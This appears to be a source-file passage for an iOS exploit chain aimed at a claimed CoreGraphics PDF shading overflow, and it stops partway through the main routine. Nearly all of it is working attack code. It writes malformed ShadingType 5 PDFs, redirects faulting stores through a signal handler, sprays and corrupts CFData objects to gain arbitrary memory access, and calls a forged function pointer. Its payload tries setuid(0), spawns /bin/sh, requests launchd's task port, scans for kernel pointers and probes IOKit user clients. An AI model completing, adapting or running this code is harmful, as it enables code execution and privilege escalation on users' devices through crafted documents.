// ---------------------------------------------------------------------------
// CVE-2026-112611 - in-process aimed WRITE, ported from the public recipe
// (natsuk1 / Rust505 / SKVLENT "entry_v545_mmap_force.c" + marksvia's measured
// store semantics).  No daemon, no entitlement, no device-side kludges:
//
//  1. a ShadingType 5 PDF whose Type 2 /Function returns FARMORE components
//     (/C0 holds NOUT=2816 copies of one literal) than the record buffer has,
//     overflows the per-vertex record during rendering;
//  2. the literal is "%.17g" of the DOUBLE whose IEEE-754 BITS are the value we
//     want in memory - the store writes exactly those 8 bytes;
//  3. on the SIGSEGV/SIGBUS the handler mach_vm_allocate()s the faulting page
//     VM_FLAGS_FIXED, fills it 0xCC, and RETURNS - the store re-executes INTO
//     our page, so the write lands in memory we own;
//  4. scan the page for the expected bits: a hit is a MEASURED, AIMED write.
//
// Parameters that are per-build (the fault signature, whether the store is the
// iOS str-wzr 4-byte zero or the 16-byte record copy) are measured here, not
// assumed: the first fault is logged with far/esr/pc before any mapping.
// ---------------------------------------------------------------------------
#import <Foundation/Foundation.h>
#import <UIKit/UIKit.h>
#import <CoreGraphics/CoreGraphics.h>
#import <IOKit/IOKitLib.h>
#import <dlfcn.h>
#import <stdio.h>
#import <string.h>
#import <stdlib.h>
#import <unistd.h>      // getuid / geteuid / setuid / getgid
#import <errno.h>       // errno / strerror
#import <stdlib.h>
#import <stdint.h>
#import <errno.h>
#import <signal.h>
#import <setjmp.h>
#import <sys/mman.h>
#import <mach/mach.h>
#import <pthread.h>
// the iOS SDK does not export mach_vm_allocate through mach.h (the public
// V545 recipe declares it extern too)
extern kern_return_t mach_vm_allocate(vm_map_t target, mach_vm_address_t *address,
                                      mach_vm_size_t size, int flags);
extern kern_return_t mach_vm_deallocate(vm_map_t target, mach_vm_address_t address,
                                        mach_vm_size_t size);
#import "Modules.h"
#import "AppDelegate.h"
#import "Util.h"

#define VPR 64
#define ROWS 2
#define NOUT 2816        // marksvia: "not tunable without changing the frame"

static void build_vertices_n(unsigned char *vs, size_t cap, int vpr, int rows) {
    size_t vn = 0; unsigned acc = 0; int nb = 0;
    int total = vpr * rows;
    for (int i = 0; i < total; i++) {
        unsigned vals[3] = { (unsigned)(0x1000 + (i % vpr) * 10),
                             (unsigned)(0x1000 + (i / vpr) * 10), 0u };
        int widths[3] = { 32, 32, 8 };
        for (int k = 0; k < 3; k++)
            for (int b = widths[k] - 1; b >= 0; b--) {
                acc = (acc << 1) | ((vals[k] >> b) & 1u);
                if (++nb == 8) {
                    if (vn < cap) vs[vn++] = (unsigned char)(acc & 0xFF);
                    acc = 0; nb = 0;
                }
            }
    }
    if (nb && vn < cap) vs[vn++] = (unsigned char)((acc << (8 - nb)) & 0xFF);
}

static void build_vertices(unsigned char *vs, size_t cap) {
    build_vertices_n(vs, cap, VPR, ROWS);
}

int write_pdf(const char *path, uint64_t bits, int nout) {
    FILE *f = fopen(path, "wb");
    if (!f) return -1;
    unsigned char vs[2048];
    build_vertices(vs, sizeof vs);
    long off[8] = {0};

    fprintf(f, "%%PDF-1.7\n%%\xe2\xe3\xcf\xd3\n");
    off[1] = ftell(f);
    fprintf(f, "1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n");
    off[2] = ftell(f);
    fprintf(f, "2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n");
    off[3] = ftell(f);
    fprintf(f, "3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] "
               "/Resources << /Shading << /Sh1 5 0 R >> >> /Contents 4 0 R >>\nendobj\n");
    off[4] = ftell(f);
    fprintf(f, "4 0 obj\n<< /Length 8 >>\nstream\n /Sh1 sh\nendstream\nendobj\n");
    size_t last = 0;
    for (size_t i = 0; i < sizeof vs; i++) if (vs[i]) last = i;
    size_t vn = last + 1;
    off[5] = ftell(f);
    fprintf(f, "5 0 obj\n<< /ShadingType 5 /ColorSpace /DeviceCMYK "
               "/BitsPerCoordinate 32 /BitsPerComponent 8 /VerticesPerRow %d "
               "/Decode [0 200 0 200 0 1] /Function 6 0 R /Length %zu >>\nstream\n", VPR, vn);
    fwrite(vs, 1, vn, f);
    fprintf(f, "\nendstream\nendobj\n");
    off[6] = ftell(f);
    double d; memcpy(&d, &bits, 8);
    fprintf(f, "6 0 obj\n<< /FunctionType 2 /Domain [0 1] /N 1 /C0 [");
    for (int i = 0; i < nout; i++) fprintf(f, "%s%.17g", i ? " " : "", d);
    fprintf(f, "] /C1 [");
    for (int i = 0; i < nout; i++) fprintf(f, "%s1.0", i ? " " : "");
    fprintf(f, "] >>\nendobj\n");
    long xref = ftell(f);
    // a REAL xref table: the previous build's PDF had none, and a parser that
    // recovers silently may have skipped the shading entirely (no fault seen)
    fprintf(f, "xref\n0 7\n0000000000 65535 f \n");
    for (int i = 1; i <= 6; i++) fprintf(f, "%010ld 00000 n \n", off[i]);
    fprintf(f, "trailer\n<< /Size 7 /Root 1 0 R >>\nstartxref\n%ld\n%%%%EOF\n", xref);
    fclose(f);
    return 0;
}

// renders and answers "did it paint?": the count of non-white pixels in the
// 64x64 bitmap.  A shading that is skipped by the parser paints nothing, so
// this separates "no fault because nothing rendered" from "no fault because
// the overflow lands silently".
static int render_pdf(const char *path) {
    CFURLRef u = CFURLCreateFromFileSystemRepresentation(kCFAllocatorDefault,
               (const UInt8 *)path, (CFIndex)strlen(path), false);
    if (!u) return -1;
    CGPDFDocumentRef doc = CGPDFDocumentCreateWithURL(u);
    CFRelease(u);
    if (!doc) return -2;
    CGPDFPageRef page = CGPDFDocumentGetPage(doc, 1);
    if (!page) { CGPDFDocumentRelease(doc); return -3; }
    CGColorSpaceRef cs = CGColorSpaceCreateDeviceRGB();
    CGContextRef ctx = CGBitmapContextCreate(NULL, 64, 64, 8, 0, cs,
                                             (CGBitmapInfo)kCGImageAlphaPremultipliedLast);
    CGColorSpaceRelease(cs);
    if (!ctx) { CGPDFDocumentRelease(doc); return -4; }
    CGContextDrawPDFPage(ctx, page);
    int painted = 0;
    uint8_t *px = CGBitmapContextGetData(ctx);
    if (px) {
        for (int i = 0; i < 64 * 64; i++) {
            uint8_t r = px[i * 4], g = px[i * 4 + 1], b = px[i * 4 + 2];
            if (r < 250 || g < 250 || b < 250) painted++;
        }
    }
    CGContextRelease(ctx);
    CGPDFDocumentRelease(doc);
    return painted;
}

// ---- V575 RCE chain: redirect + CFData corruption globals -------------------
// The public V575 chain (Rust505/CVE-2026-112611, entry_v555_sandbox escape.c)
// turns the aimed store into an EXACT hit: the SIGSEGV handler decodes the
// faulting STR (immediate on iOS 26, register on iOS 27), rewrites its base
// register in the ucontext to target-offset, and returns - the store
// re-executes and lands exactly on the address we chose.  g_rce_mode arms that
// branch; without it the handler keeps the V545 mmap-force behaviour.
static volatile int       g_rce_mode = 0;
static volatile uintptr_t g_rce_target = 0;
static volatile int       g_rce_redirected = 0;
// A fault budget for the handler.  Without it a geometry whose store cannot be
// redirected (decode fails, or the redirected target faults again) makes the
// handler return, the instruction re-fault, and the loop spin forever inside
// render_pdf - which is exactly what the RCE chain did for 3+ minutes with no
// output at all.  Past the budget the handler longjmps back to the probe.
static volatile int       g_faults = 0;
#define RCE_FAULT_MAX 48
// Redirects per probe.  The redirect itself works (it lands the store exactly
// on g_rce_target), but the CoreGraphics code around it re-loads the same
// broken base register on every loop iteration, so an uncapped redirect spins
// forever - rce6.txt showed ~670k redirects and render_pdf never returned.
// Past the cap the handler falls through to the mmap path, the render finishes,
// and the caller can check CFDataGetLength().
static volatile int       g_redirects = 0;
#define RCE_REDIRECT_MAX 4
// The victim CFData, so the handler can report its length at the moment the
// redirect budget is spent (the module's own check never runs - see rce_bail).
static volatile CFDataRef g_rce_cfd = NULL;
// The victim's ORIGINAL byte pointer, saved before we rewrote _bytes - the
// payload needs it to scan the spray (CFDataGetBytePtr is useless afterwards).
static volatile uintptr_t g_rce_d0bytes = 0;

// ARM64 STR decoder: immediate (integer 0x39 / SIMD-FP 0x3D / STUR 0x38) and
// register (SIMD-FP 0x3C, option==3 && S==1 - the iOS 27 form).
static int rce_decode_str(uint32_t insn, int *is_reg, int *rn,
                          int64_t *imm, int *rm, int *shift) {
    if ((insn & 0x3F200000) == 0x39000000 || (insn & 0x3F200000) == 0x3D000000) {
        uint32_t sz = (insn >> 30) & 0x3;
        *is_reg = 0; *rn = (insn >> 5) & 0x1F;
        *imm = (int64_t)(((insn >> 10) & 0xFFF) << sz);
        return 0;
    }
    if ((insn & 0x3F200C00) == 0x38000000) {
        int32_t imm9 = (int32_t)((insn >> 12) & 0x1FF);
        if (imm9 & 0x100) imm9 -= 0x200;
        *is_reg = 0; *rn = (insn >> 5) & 0x1F; *imm = (int64_t)imm9;
        return 0;
    }
    if ((insn & 0x3F000000) == 0x3C000000 && ((insn >> 10) & 3) == 2) {
        uint32_t option = (insn >> 13) & 7;
        uint32_t S = (insn >> 12) & 1;
        if (option == 3 && S == 1) {
            *is_reg = 1; *rn = (insn >> 5) & 0x1F;
            *rm = (insn >> 16) & 0x1F; *shift = 3;
            return 0;
        }
    }
    return -1;
}

// ---- the in-handler map (V545 recipe) -------------------------------------
static sigjmp_buf          g_jb;
static volatile sig_atomic_t g_in_h = 0;
static volatile sig_atomic_t g_in_probe = 0;
static volatile pthread_t   g_tid;
static volatile uintptr_t   g_far = 0, g_pc = 0, g_esr = 0;
static volatile int         g_sig = 0;
static volatile int         g_mapped = 0;
static volatile uintptr_t   g_page = 0;
#define NPAGES 16
#define PAGESZ 0x4000ULL

static void force_handler(int sig, siginfo_t *si, void *uc);
static int  sig_of(int s) { return s; }   // defined below

// Bail back to the probe instead of ever handing the signal to the default
// action.  The old `signal(sig, SIG_DFL); return;` branches were what killed the
// process: once SIG_DFL was installed, the NEXT fault (SEGV_ACCERR at a bogus
// redirect target) was no longer ours - the app's own tracer caught it and did
// _exit(0), which is why the RCE chain vanished with no handler log at all.
static void rce_bail(const char *why) {
    AvePost([NSString stringWithFormat:@"112611 RCE: handler bail - %s", why]);
    g_in_h = 0;
    if (g_in_probe) { siglongjmp(g_jb, 1); return; }
    // NOT inside a probe: a CoreGraphics worker thread keeps executing the
    // faulting code on its own.  Re-installing ourselves here turns that into
    // an endless fault/bail loop (rce7.txt: 627,610 bails, 31 MB of log, and the
    // module never reaches its verdict).  Hand the signal back to the default
    // action so the process ends now and the app's own tracer records the
    // receipt for the next launch to read back.
    signal(sig_of(SIGSEGV), SIG_DFL);
    signal(sig_of(SIGBUS), SIG_DFL);
}

static void force_handler(int sig, siginfo_t *si, void *uc) {
    if (g_in_h) { rce_bail("re-entered while already handling"); return; }
    // g_in_probe is the gate; the thread check is NOT.  CGContextDrawPDFPage
    // raises the fault on a CoreGraphics worker thread, not on the thread that
    // called render_pdf, so matching g_tid here made every fault bail out
    // ("not the probing thread", dozens per run) and the redirect never ran.
    // Log both pointers once so the relationship is on record.
    if (!g_in_probe) { rce_bail("not inside a probe"); return; }
    {
        static int logged = 0;
        if (!logged) {
            logged = 1;
            AvePost([NSString stringWithFormat:@"112611 RCE: fault on thread %p, probe thread %p",
                      (void *)pthread_self(), (void *)(pthread_t)g_tid]);
        }
    }
    // Hard bail: past the fault budget, leave the store alone and return to the
    // probe instead of re-executing a faulting instruction forever.
    if (++g_faults > RCE_FAULT_MAX) {
        AvePost([NSString stringWithFormat:@"112611 RCE: fault budget %d exhausted - bailing out",
                  RCE_FAULT_MAX]);
        g_in_h = 0;
        siglongjmp(g_jb, 1);
    }
    g_in_h = 1;
    uintptr_t far = (uintptr_t)si->si_addr;
    ucontext_t *u = (ucontext_t *)uc;
    g_far = far; g_sig = sig;
    if (u) { g_esr = u->uc_mcontext->__es.__esr; g_pc = u->uc_mcontext->__ss.__pc; }
    AvePost([NSString stringWithFormat:@"112611 FAULT sig=%d far=%#llx pc=%#llx esr=%#08llx WnR=%d",
             sig, (unsigned long long)far, (unsigned long long)g_pc,
             (unsigned long long)g_esr, (int)((g_esr >> 6) & 1)]);
    // V575 redirect: decode the faulting store and REWRITE its base register
    // so the re-executed instruction lands exactly on g_rce_target.
    if (g_rce_mode && u) {
        uint32_t insn = *(volatile uint32_t *)(uintptr_t)g_pc;
        int is_reg = 0, rn = -1, rm = -1, shift = 3;
        int64_t imm = 0;
        AvePost([NSString stringWithFormat:@"112611 RCE: faulting insn %#08x at %#llx",
                  insn, (unsigned long long)g_pc]);
        if (rce_decode_str(insn, &is_reg, &rn, &imm, &rm, &shift) == 0) {
            uintptr_t new_base;
            if (is_reg) {
                uintptr_t rmv = (uintptr_t)u->uc_mcontext->__ss.__x[rm];
                new_base = g_rce_target - (rmv << shift);
                AvePost([NSString stringWithFormat:@"112611 RCE: reg redirect rn=x%d rm=x%d "
                          "(val=%#llx) -> new_base=%#llx", rn, rm,
                          (unsigned long long)rmv, (unsigned long long)new_base]);
            } else {
                new_base = g_rce_target - (uintptr_t)imm;
                AvePost([NSString stringWithFormat:@"112611 RCE: imm redirect rn=x%d "
                          "off=%#llx -> new_base=%#llx", rn,
                          (unsigned long long)imm, (unsigned long long)new_base]);
            }
            // A redirect whose base underflows (or overshoots) into a
            // non-canonical / kernel address is worse than no redirect: the
            // re-executed store then takes SEGV_ACCERR at a bogus low address -
            // the exact 0x10000076c the forensic log recorded.  Reject it and
            // fall through to the mmap path instead.
            if (new_base < 0x1000ULL || new_base > 0x800000000000ULL) {
                AvePost([NSString stringWithFormat:@"112611 RCE: new_base=%#llx is not a "
                          "plausible user address - rejecting the redirect",
                          (unsigned long long)new_base]);
            } else if (++g_redirects > RCE_REDIRECT_MAX) {
                // The stores have already landed RCE_REDIRECT_MAX times on
                // g_rce_target.  Report the victim's length HERE, from the
                // handler: the module's own check never gets to run because the
                // worker thread keeps faulting after the probe returns.
                AvePost([NSString stringWithFormat:@"112611 RCE: redirect budget %d reached - "
                          "falling back to mmap; CFDataGetLength(d0)=%ld",
                          RCE_REDIRECT_MAX, (long)CFDataGetLength(g_rce_cfd)]);
            } else {
            u->uc_mcontext->__ss.__x[rn] = new_base;
            g_rce_redirected = 1;
            // Measure the victim HERE, at the instant the store is about to land
            // on g_rce_target.  The module's own check never gets to run: the
            // CoreGraphics worker thread faults again straight afterwards and the
            // process dies before render_pdf returns.
            if (g_rce_cfd) {
                AvePost([NSString stringWithFormat:@"112611 RCE: STORE ARMED -> "
                          "CFDataGetLength(d0)=%ld (was 256; >0x1000 means the "
                          "length field is CORRUPTED)",
                          (long)CFDataGetLength(g_rce_cfd)]);
            }
            g_in_h = 0;
            return;                      // re-execute: the store hits g_rce_target
            }
        }
        AvePost(@"112611 RCE: store decode failed - mmap-force fallback");
    }
    // map the faulting page and let the store retry into OUR memory
    mach_vm_address_t p = (mach_vm_address_t)(far & ~(PAGESZ - 1));
    int ok = 0;
    for (int i = 0; i < NPAGES; i++) {
        kern_return_t kr = mach_vm_allocate(mach_task_self(), &p, PAGESZ, VM_FLAGS_FIXED);
        if (kr == KERN_SUCCESS) { memset((void *)(uintptr_t)p, 0xCC, PAGESZ); ok++; }
        p += PAGESZ;
    }
    if (ok > 0) {
        g_page = (uintptr_t)(far & ~(PAGESZ - 1));
        g_mapped = 1;
        AvePost([NSString stringWithFormat:@"112611 mapped %d/%d pages at %#llx - the store retries into OUR memory",
                 ok, NPAGES, (unsigned long long)g_page]);
        g_in_h = 0;
        return;                      // retry the store
    }
    g_in_h = 0;
    siglongjmp(g_jb, 1);
}

// ---- the silent-write carpet -------------------------------------------------
// 11 lengths rendered with NO fault at all (measured 19 Nov), which is marksvia's
// "no HIT but the process survived" branch: the overflow writes into mapped heap
// memory.  A marked carpet is how that becomes visible - the same method that
// proved the 86950 primitive.  The write VALUE is our aim bits, so a changed
// word is both proof and a read of the primitive's content.
#define NCAR 24
static const size_t CAR_SZ[] = { 4096, 8192, 16384, 22528, 32768 };  // 22528 = NOUT*8
#define NCARS (int)(sizeof CAR_SZ / sizeof CAR_SZ[0])

static void carpet_fill(void *p, size_t n, int d) {
    uint16_t *m = (uint16_t *)p;
    size_t n16 = n / 2;
    for (size_t j = 0; j < n16; j++) {
        uint16_t v = (uint16_t)(0x0100 + (j & 0xFF));
        if (d >= 0 && (j == 1024 || j == 1025)) v = (uint16_t)(0xD000 + d);
        m[j] = v;
    }
}

// Type 4 (PostScript calculator) function - marksvia's step 3/4: a pointer-sized
// integer is a DENORMAL double, and the PDF decimal parser zeroes a denormal
// literal, so Type 2 /C0 cannot carry a real address.  The calculator builds it
// by integer arithmetic instead: <m> 2 -1074 exp mul -> the double whose BITS
// are exactly m, and the value is duplicated to NOUT outputs.
int write_pdf4(const char *path, uint64_t mantissa, int nout, int vpr, int rows) {
    FILE *f = fopen(path, "wb");
    if (!f) return -1;
    static unsigned char vs[1 << 20];
    size_t need = (size_t)vpr * rows * 72 / 8 + 16;
    if (need > sizeof vs) return -1;
    build_vertices_n(vs, sizeof vs, vpr, rows);
    size_t last = 0;
    for (size_t i = 0; i < sizeof vs; i++) if (vs[i]) last = i;
    size_t vn = last + 1;
    long off[8] = {0};

    fprintf(f, "%%PDF-1.7\n%%\xe2\xe3\xcf\xd3\n");
    off[1] = ftell(f);
    fprintf(f, "1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n");
    off[2] = ftell(f);
    fprintf(f, "2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n");
    off[3] = ftell(f);
    fprintf(f, "3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] "
               "/Resources << /Shading << /Sh1 5 0 R >> >> /Contents 4 0 R >>\nendobj\n");
    off[4] = ftell(f);
    fprintf(f, "4 0 obj\n<< /Length 8 >>\nstream\n /Sh1 sh\nendstream\nendobj\n");
    off[5] = ftell(f);
    fprintf(f, "5 0 obj\n<< /ShadingType 5 /ColorSpace /DeviceCMYK "
               "/BitsPerCoordinate 32 /BitsPerComponent 8 /VerticesPerRow %d "
               "/Decode [0 200 0 200 0 1] /Function 6 0 R /Length %zu >>\nstream\n", vpr, vn);
    fwrite(vs, 1, vn, f);
    fprintf(f, "\nendstream\nendobj\n");
    off[6] = ftell(f);
    size_t cap = (size_t)nout * 8 + 512;
    char *body = malloc(cap);
    if (!body) { fclose(f); return -1; }
    size_t n = 0;
    n += (size_t)snprintf(body + n, cap - n, "{ pop %llu 2 -1074 exp mul",
                          (unsigned long long)mantissa);
    for (int i = 1; i < nout; i++)
        n += (size_t)snprintf(body + n, cap - n, " dup");
    n += (size_t)snprintf(body + n, cap - n, " }");
    fprintf(f, "6 0 obj\n<< /FunctionType 4 /Domain [0 1] /Range [");
    for (int i = 0; i < nout; i++) fprintf(f, "%s0 1", i ? " " : "");
    fprintf(f, "] /Length %zu >>\nstream\n%s\nendstream\nendobj\n", n, body);
    free(body);
    long xref = ftell(f);
    fprintf(f, "xref\n0 7\n0000000000 65535 f \n");
    for (int i = 1; i <= 6; i++) fprintf(f, "%010ld 00000 n \n", off[i]);
    fprintf(f, "trailer\n<< /Size 7 /Root 1 0 R >>\nstartxref\n%ld\n%%%%EOF\n", xref);
    fclose(f);
    return 0;
}

// ---- the V575 chain proper -------------------------------------------------
// aimed write (via the redirect) of a huge CFIndex into CFData._length ->
// the object's byte view spans the heap -> relative write into a second
// CFData's _bytes -> that view becomes an arbitrary process R/W (data only,
// no PAC involved) -> finally a forged function pointer is called and the
// result reported honestly (an arm64e-signed slot refuses a forged pointer).
#define RCE_SPRAY 200
#define RCE_EXT_SZ 0x100

static void (*g_rce_cb)(void) = NULL;
static volatile int g_rce_fired = 0;
static uint64_t g_rce_canary = 0x1122334455667788ULL;

// ---- the payload: this is where ROOT is attempted --------------------------
// It runs as a real function call through the forged pointer, i.e. with our
// process's full privileges.  Everything a normal app can do, it can do; the
// question this answers is what the SANDBOX and the kernel actually allow.
static void rce_payload(void) {
    g_rce_fired = 1;
    AvePost(@"112611 RCE: payload executed - arbitrary code reached through the PDF primitive");

    uid_t ru = getuid(), eu = geteuid();
    AvePost([NSString stringWithFormat:@"112611 RCE: identity before -> uid=%d euid=%d gid=%d",
              ru, eu, getgid()]);

    // 1. direct escalation attempt
    errno = 0;
    int sr = setuid(0);
    int se = errno;
    AvePost([NSString stringWithFormat:@"112611 RCE: setuid(0) -> %d errno=%d (%s); euid now %d",
              sr, se, strerror(se), geteuid()]);

    // 2. what the kernel says about us (sandbox profile, entitlements)
    {
        char q[64];
        snprintf(q, sizeof q, "/bin/sh -c \"id; csrutil status 2>/dev/null; ls -la /var/root 2>&1 | head -3\"");
        FILE *pp = popen(q, "r");
        if (pp) {
            char line[512];
            while (fgets(line, sizeof line, pp)) {
                size_t L = strlen(line);
                while (L && (line[L-1] == '\n' || line[L-1] == '\r')) line[--L] = 0;
                if (L) AvePost([NSString stringWithFormat:@"112611 RCE: shell> %s", line]);
            }
            pclose(pp);
        } else {
            AvePost(@"112611 RCE: popen(/bin/sh) FAILED - no shell in the sandbox");
        }
    }

    // 3. task_for_pid on launchd.  We carry get-task-allow, so this is the one
    // privileged call that is not automatically refused - and a task port for
    // pid 1 would give us its memory, hence its ucred.
    {
        mach_port_t tp = 0;
        kern_return_t kr = task_for_pid(mach_task_self(), 1, &tp);
        AvePost([NSString stringWithFormat:@"112611 RCE: task_for_pid(launchd=1) -> kr=%d "
                  "port=%#x", kr, tp]);
        if (kr == KERN_SUCCESS && tp) {
            pid_t p = 0;
            task_for_pid(mach_task_self(), 1, &tp);
            AvePost(@"112611 RCE: launchd task port OBTAINED");
            mach_port_deallocate(mach_task_self(), tp);
        }
        // and on our own pid, as a control
        kr = task_for_pid(mach_task_self(), getpid(), &tp);
        AvePost([NSString stringWithFormat:@"112611 RCE: task_for_pid(self) -> kr=%d (control)",
                  kr]);
    }

    // 4. hunt for KERNEL pointers in our own process.  Direct setuid(0) is
    // blocked by the sandbox, so the only way to uid 0 is a kernel write.
    // A kernel address in our heap is the first step: with the offsets derived
    // from this build's kernelcache (OFFSETS-24A5380h.md) it locates the
    // kernel base, and from there current_proc / ucred.
    {
        uint64_t found = 0, kmin = ~0ULL, kmax = 0;
        // Scan the ORIGINAL byte pointer of the victim.  CFDataGetBytePtr() is
        // useless here: we deliberately rewrote _bytes to point at our callback,
        // so it no longer describes the spray.
        uint8_t *base = (uint8_t *)(uintptr_t)g_rce_d0bytes;
        if (!base) base = (uint8_t *)&g_rce_canary;
        AvePost([NSString stringWithFormat:@"112611 RCE: kernel scan from %#llx (256 KiB)",
                  (unsigned long long)(uintptr_t)base]);
        uint64_t *w = (uint64_t *)base;
        size_t nw = (256 * 1024) / 8;
        for (size_t i = 0; i < nw; i++) {
            uint64_t v = w[i];
            if (v >= 0xffffff8000000000ULL && v < 0xffffff8090000000ULL) {
                if (found < 8)
                    AvePost([NSString stringWithFormat:@"112611 RCE: kernel ptr @ +%#zx -> %#llx",
                              i * 8, (unsigned long long)v]);
                found++;
                if (v < kmin) kmin = v;
                if (v > kmax) kmax = v;
            }
        }
        AvePost([NSString stringWithFormat:@"112611 RCE: kernel scan -> %llu pointers, "
                  "range %#llx .. %#llx (slide candidate %#llx)",
                  (unsigned long long)found, (unsigned long long)kmin,
                  (unsigned long long)kmax, (unsigned long long)(kmin & ~0xfffffULL)]);
    }

    // 5. kernel attack surface: which user clients can a sandboxed app actually
    // open?  AVE (CVE-2026-84607) is the live kernel bug on this build, but its
    // userclient refused to open earlier.  Measure every candidate in one run.
    {
        struct { const char *name; const char *cls; } cands[] = {
            {"AppleAVEVideoEncoder", "AppleAVEVideoEncoder"},
            {"AppleAVE2",            "AppleAVE2"},
            {"AppleAVE",             "AppleAVE"},
            {"IOSurfaceRoot",        "IOSurfaceRoot"},
            {"IOSurface",            "IOSurface"},
            {"IOGPUFamily",          "IOGPUFamily"},
            {"IOGPU",                "IOGPU"},
            {"AppleJPEGDriver",      "AppleJPEGDriver"},
            {"AppleM2ScalerCSCDriver","AppleM2ScalerCSCDriver"},
            {"AppleKeyStore",        "AppleKeyStore"},
            {"IOTimeSync",           "IOTimeSync"},
            {"IOHIDEventService",    "IOHIDEventService"},
        };
        int nc = (int)(sizeof cands / sizeof cands[0]);
        int opened = 0;
        for (int i = 0; i < nc; i++) {
            io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
                                IOServiceNameMatching(cands[i].cls));
            if (!svc) {
                AvePost([NSString stringWithFormat:@"112611 RCE: IOKit %-22s -> no service",
                          cands[i].name]);
                continue;
            }
            io_connect_t c = 0;
            kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &c);
            AvePost([NSString stringWithFormat:@"112611 RCE: IOKit %-22s -> IOServiceOpen kr=%d %@",
                      cands[i].name, kr,
                      kr == KERN_SUCCESS ? @"(OPEN)" : @"(refused)"]);
            if (kr == KERN_SUCCESS) { opened++; IOServiceClose(c); }
            IOObjectRelease(svc);
        }
        AvePost([NSString stringWithFormat:@"112611 RCE: kernel surface -> %d/%d user "
                  "clients openable from the sandbox", opened, nc]);
    }

    // 6. marker file
    NSString *mp = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                    NSUserDomainMask, YES).firstObject
                    stringByAppendingPathComponent:@"rce_marker.txt"];
    NSString *rep = [NSString stringWithFormat:
                     @"PHANTOM-RCE-OK uid=%d euid=%d setuid0=%d(%s)",
                      ru, eu, sr, strerror(se)];
    [rep writeToFile:mp atomically:YES encoding:NSUTF8StringEncoding error:nil];
    AvePost([NSString stringWithFormat:@"112611 RCE: marker written: %@", rep]);
}

// Install force_handler on an alternate stack.  ONLY ModShading5Force used to
// do this, so ModShading5RCE ran render_pdf with the app's own startup tracer
// still installed: the first fault was swallowed by that tracer, which does
// _exit(0) - which is exactly the silent disappearance (and the forensic
// 'SIGNAL 11 si_code=2 si_addr=0x10000076c' line) with no handler log at all.
static void rce_install_handler(void) {
    struct sigaction sa; memset(&sa, 0, sizeof sa);
    sa.sa_sigaction = force_handler;
    sa.sa_flags = SA_SIGINFO | SA_ONSTACK | SA_NODEFER;
    sigemptyset(&sa.sa_mask);
    static char alt[256 * 1024];
    stack_t ss; ss.ss_sp = alt; ss.ss_size = sizeof alt; ss.ss_flags = 0;
    sigaltstack(&ss, NULL);
    sigaction(SIGSEGV, &sa, NULL);
    sigaction(SIGBUS,  &sa, NULL);
    sigaction(SIGTRAP, &sa, NULL);
}

NSString *ModShading5RCE(void) {
    // The handler has to be OURS before render_pdf runs, or the app's startup
    // tracer takes the first fault and _exit(0)s - see rce_install_handler.
    rce_install_handler();
    NSString *dir = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                     NSUserDomainMask, YES).firstObject ?: NSTemporaryDirectory();
    NSString *pdfPath = [dir stringByAppendingPathComponent:@"f112611_rce.pdf"];
    const char *path = pdfPath.fileSystemRepresentation;

    static CFDataRef datas[RCE_SPRAY];
    static uint8_t *exts[RCE_SPRAY];
    int n = 0;
    for (int i = 0; i < RCE_SPRAY; i++) {
        uint8_t *ext = malloc(RCE_EXT_SZ);
        if (!ext) break;
        memset(ext, 0x41 + (i % 26), RCE_EXT_SZ);
        CFDataRef d = CFDataCreateWithBytesNoCopy(kCFAllocatorDefault, ext,
                                                  RCE_EXT_SZ, kCFAllocatorNull);
        if (!d) { free(ext); break; }
        datas[n] = d; exts[n] = ext; n++;
    }
    AvePost([NSString stringWithFormat:@"112611 RCE: CFData spray %d x %d B", n, RCE_EXT_SZ]);
    if (n < 2) {
        for (int i = 0; i < n; i++) { CFRelease(datas[i]); free(exts[i]); }
        return @"112611 RCE: spray failed";
    }
    CFDataRef d0 = datas[0], d1 = datas[1];
    uintptr_t d0_addr = (uintptr_t)d0, d1_addr = (uintptr_t)d1;
    uintptr_t d0_bytes = (uintptr_t)CFDataGetBytePtr(d0);
    uintptr_t d1_bytes = (uintptr_t)CFDataGetBytePtr(d1);

    // d1._bytes offset: scan the first qwords for the byte pointer itself
    uint64_t *d1w = (uint64_t *)d1_addr;
    int bytes_off = -1;
    for (int i = 0; i < 8; i++)
        if (d1w[i] == (uint64_t)d1_bytes) { bytes_off = i * 8; break; }
    AvePost([NSString stringWithFormat:@"112611 RCE: d0=%#llx d1=%#llx d0_bytes=%#llx "
              "d1_bytes=%#llx _bytes_off=+%d", (unsigned long long)d0_addr,
              (unsigned long long)d1_addr, (unsigned long long)d0_bytes,
              (unsigned long long)d1_bytes, bytes_off]);
    if (bytes_off < 0) {
        for (int i = 0; i < n; i++) { CFRelease(datas[i]); free(exts[i]); }
        return @"112611 RCE: d1._bytes offset not found";
    }

    // The value: a CFIndex whose BITS the Type-4 calculator builds exactly
    // (<m> 2 -1074 exp mul lands on the denormal whose bits are m).
    // The faulting store is a 32-bit STR (0xb9000edf = str w31,[x22,#0xc]), so
    // only the LOW 32 bits of each output reach memory.  0x0000000100000000 has
    // zero low bits - that is why the victim's length came back 0 instead of
    // huge.  0x00000001FFFFFFFF puts 0xFFFFFFFF in the low half and 1 in the
    // high half, so the 8-byte _length at d0+0x10 becomes
    // 0x00000001FFFFFFFF (~8 GB) - far past the 0x1000 the chain checks for.
    uint64_t m = 0x00000001FFFFFFFFULL;
    struct { int rows, vpr, nout; } geo[] = {
        { 2, 64, 2816 }, { 256, 136, 256 }, { 2, 64, 256 },
        { 256, 64, 256 }, { 64, 136, 1024 }, { 8, 136, 2816 },
    };
    int ng = (int)(sizeof geo / sizeof geo[0]);
    // Candidate offsets for _length.  The first three are the classic CFData
    // layout; the rest are derived from the _bytes offset the groom actually
    // MEASURED (bytes_off, +40 on this build) - writing at +0x10 changed
    // CFDataGetBytePtr, which proves +0x10 is not _length on this object.
    uintptr_t len_offs[8];
    int nlo = 0;
    len_offs[nlo++] = 0x10;
    len_offs[nlo++] = 0x18;
    len_offs[nlo++] = 0x20;
